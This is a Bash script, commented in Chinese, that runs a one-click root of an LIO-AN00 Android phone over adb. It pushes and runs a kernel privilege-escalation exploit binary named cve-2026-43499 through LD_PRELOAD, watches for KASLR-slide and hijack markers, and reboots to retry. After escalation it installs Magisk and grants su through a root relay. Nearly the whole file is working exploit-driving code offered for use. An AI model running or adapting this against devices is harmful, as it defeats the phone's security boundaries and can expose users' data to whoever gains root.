#!/usr/bin/env bash
# oneclick_an00.sh — LIO-AN00 提权 + Magisk 一键流程（Linux 版，等价于 一键root.bat）
#
# 用法:
#   bash repro/linux/oneclick_an00.sh [轮数] [模块zip]
#
# 失败模式（见 docs/lion-port踩坑总记录.md §8.2）:
#   ret=0            -> 写原语没落地, 同 boot 可重试
#   ENOTTY (页坏)    -> 必须重启
# 本脚本一律按"重启重试"处理，冷启动成功率最高。
set -u

ROUNDS=${1:-3}
MODZIP=${2:-}
HERE=$(cd "$(dirname "$0")/../.." && pwd)
BIN="$HERE/lion-port/build/LIO-AN00/bin"
RDIR=/data/local/tmp/magisk-adb
ADB=${REPRO_ADB:-adb}
LOG="$HERE/work/logs/oneclick_an00_$(date +%Y%m%d_%H%M%S).log"

ENVSTR="LD_PRELOAD=/data/local/tmp/cve.so EXP_LOG=1 ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=8 SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 /system/bin/true"

mkdir -p "$(dirname "$LOG")"
say() { printf '%s\n' "$*" | tee -a "$LOG"; }

wait_boot() {
  local i
  for i in $(seq 1 80); do
    [ "$($ADB shell getprop sys.boot_completed 2>/dev/null | tr -d '\r')" = "1" ] && return 0
    sleep 3
  done
  return 1
}

# 等 framework 真正可用（system_server 起来、package 服务在）。
# sys.boot_completed=1 只说明 boot 阶段结束，重启后可能还要几十秒
# 才有 package 服务；这段时间 adb install / pm 会失败。
wait_framework() {
  local i
  for i in $(seq 1 30); do
    $ADB shell service check package 2>/dev/null | grep -q "found" && return 0
    sleep 3
  done
  return 1
}

reconnect() {
  # ★ 2026-12-02: 不再 adb kill-server。
  #   1) kill-server 会重建整个 adb 服务端，在容器/沙箱（看不到
  #      /dev/bus/usb）里会把设备整个弄丢，只能手动恢复；
  #   2) 它还会连带杀掉设备上 adbd 的进程组，把挂在 adbd 下的 holder
  #      （stability keeper 等 holder 进程）一起干掉。
  # adb reconnect 只重置当前 transport，效果够用。
  $ADB reconnect >/dev/null 2>&1
  sleep 2
  local i
  for i in $(seq 1 20); do
    $ADB shell true >/dev/null 2>&1 && return 0
    sleep 3
  done
  return 1
}

# 等 adb 就绪：刚开机 / USB 重新枚举 / 锁屏后 USB 调试被系统掐掉时，
# 第一次 adb shell 常常拿不到设备，直接做型号检查会误报"不是 LIO-AN00"。
for _w in $(seq 1 40); do
  [ "$($ADB get-state 2>/dev/null | tr -d '\r')" = "device" ] && break
  [ "$_w" = "1" ] && say "[i] 等待 adb 连接设备..."
  sleep 3
done
model=$($ADB shell getprop ro.product.model 2>/dev/null | tr -d '\r')
for _w in 1 2 3 4 5; do
  [ -n "$model" ] && break
  sleep 3
  model=$($ADB shell getprop ro.product.model 2>/dev/null | tr -d '\r')
done
say "============================================================"
say "  LIO-AN00 一键 root   设备=$model  轮数=$ROUNDS"
say "  日志: $LOG"
say "============================================================"
if [ "$model" != "LIO-AN00" ]; then
  say "[!] 警告: 当前设备不是 LIO-AN00（$model），偏移不匹配，已中止"
  exit 2
fi

# ---------- 阶段 0: 已有 relay？ ----------
$ADB push "$HERE/repro/bin/hu" /data/local/tmp/hu >/dev/null 2>&1
$ADB shell "chmod 755 /data/local/tmp/hu" >/dev/null 2>&1
if $ADB shell "/data/local/tmp/hu -c id" 2>/dev/null | grep -q "uid=0"; then
  say "[i] 已有 root 通道，跳过提权"
  OWES_UI=1
else
  # ---------- 阶段 1: 提权 ----------
  OK=0
  for r in $(seq 1 "$ROUNDS"); do
    say ""
    say "---------- 阶段1 提权 第 $r/$ROUNDS 轮 ----------"
    if ! wait_boot; then say "[x] 设备没起来"; reconnect; continue; fi
    $ADB shell "rm -f /data/local/tmp/.cve_miscfops_poison /data/local/tmp/exp.log" >/dev/null 2>&1
    $ADB push "$BIN/cve-2026-43499" /data/local/tmp/cve.so >/dev/null 2>&1
    $ADB shell "chmod 755 /data/local/tmp/cve.so" >/dev/null 2>&1
    UP=$($ADB shell cat /proc/uptime 2>/dev/null | awk '{print $1}')
    say "  内核 uptime=$UP  执行 exploit..."
    OUT=$($ADB shell "$ENVSTR" 2>&1)
    printf '%s\n' "$OUT" | tail -25 >> "$LOG"

    if printf '%s' "$OUT" | grep -q "redirect live" &&
       printf '%s' "$OUT" | grep -q "root=1" &&
       printf '%s' "$OUT" | grep -q "exploit completed"; then
      say "  [OK] 提权成功"
      printf '%s' "$OUT" | grep -E "redirect live|exploit completed|slide-kaslr-ok" | tee -a "$LOG"
      printf '%s' "$OUT" | grep -oE "base=[0-9a-f]+" | head -1 > "$HERE/work/logs/last_base.txt"
      OK=1
      break
    fi

    if printf '%s' "$OUT" | grep -q "probe SET_NAME=-1/25"; then
      say "  [x] 页坏（CFI ENOTTY）-> 需要重启"
    elif printf '%s' "$OUT" | grep -q "misc_fops mismatch ret=0"; then
      say "  [x] 写原语没落地（not_hijacked）"
    else
      say "  [x] 本轮失败；最后几行："
      printf '%s\n' "$OUT" | grep -E "\[-\]|\[x\]|failed|mismatch" | tail -6 | sed 's/^/      /' | tee -a "$LOG"
    fi

    [ "$r" -lt "$ROUNDS" ] || break
    say "  重启重试..."
    $ADB reboot >/dev/null 2>&1
    sleep 5
    reconnect
    wait_boot || say "  [!] 等待开机超时"
  done
  if [ "$OK" != "1" ]; then
    say ""
    say "[FAIL] $ROUNDS 轮都失败 —— 先冷却 10~15 分钟再试（设备疲劳）"
    exit 1
  fi
fi

# ---------- 阶段 2: Magisk live 安装 ----------
say ""
say "---------- 阶段2 安装 Magisk ----------"
if ! wait_framework; then
  say "  [!] package 服务还没就绪（framework 可能还在重启），再等 15s"
  sleep 15
  wait_framework || say "  [!] framework 仍未就绪，继续（管理器 APK 可能装不上）"
fi
PAY="$HERE/repro/bin/magisk-payload"
$ADB push "$HERE/repro/bin/hu" /data/local/tmp/hu >/dev/null 2>&1
$ADB shell "chmod 755 /data/local/tmp/hu" >/dev/null 2>&1
$ADB shell "mkdir -p $RDIR/assets" >/dev/null 2>&1
for f in magisk magisk32 magiskboot magiskinit magiskpolicy busybox; do
  $ADB push "$PAY/arm64-v8a/$f" "$RDIR/$f" >/dev/null 2>&1
done
for f in addon.d.sh app_functions.sh boot_patch.sh module_installer.sh uninstaller.sh util_functions.sh; do
  $ADB push "$PAY/assets/$f" "$RDIR/assets/$f" >/dev/null 2>&1
done
$ADB push "$HERE/repro/bin/magisk-43499-device.sh" "$RDIR/setup.sh" >/dev/null 2>&1
if [ -n "$MODZIP" ]; then
  $ADB push "$MODZIP" /data/local/tmp/repro_module.zip >/dev/null 2>&1
  $ADB shell "/data/local/tmp/hu sh $RDIR/setup.sh up /data/local/tmp/repro_module.zip" 2>&1 | tee -a "$LOG"
else
  $ADB shell "/data/local/tmp/hu sh $RDIR/setup.sh up" 2>&1 | tee -a "$LOG"
fi

if ! $ADB shell pm list packages 2>/dev/null | grep -q com.topjohnwu.magisk; then
  say "  安装 Magisk 管理器..."
  if ! $ADB install -r -g "$HERE/repro/bin/Magisk-31.1.apk" >> "$LOG" 2>&1; then
    say "  [!] 管理器安装失败（framework 未就绪时常见）；root / 命令行 su 不受影响"
    say "      稍后可手动: adb install -r -g repro/bin/Magisk-31.1.apk"
  fi
fi
MGRUID=$($ADB shell cmd package list packages -U com.topjohnwu.magisk 2>/dev/null |
  grep -oE "uid:[0-9]+" | cut -d: -f2)
[ -z "$MGRUID" ] && MGRUID=10120
$ADB push "$HERE/repro/bin/grant.sh" /data/local/tmp/grant.sh >/dev/null 2>&1
$ADB shell "/data/local/tmp/hu sh /data/local/tmp/grant.sh 2000 $MGRUID" >> "$LOG" 2>&1

say ""
say "============================================================"
say "  结果"
say "============================================================"
$ADB shell "/data/local/tmp/hu -c id" 2>&1 | grep "uid=0" | tee -a "$LOG"
$ADB shell "/data/local/tmp/hu magisk -v" 2>&1 | tee -a "$LOG"
$ADB shell "su -c id" 2>&1 | grep "uid=0" | tee -a "$LOG"
say ""
say "日志: $LOG"
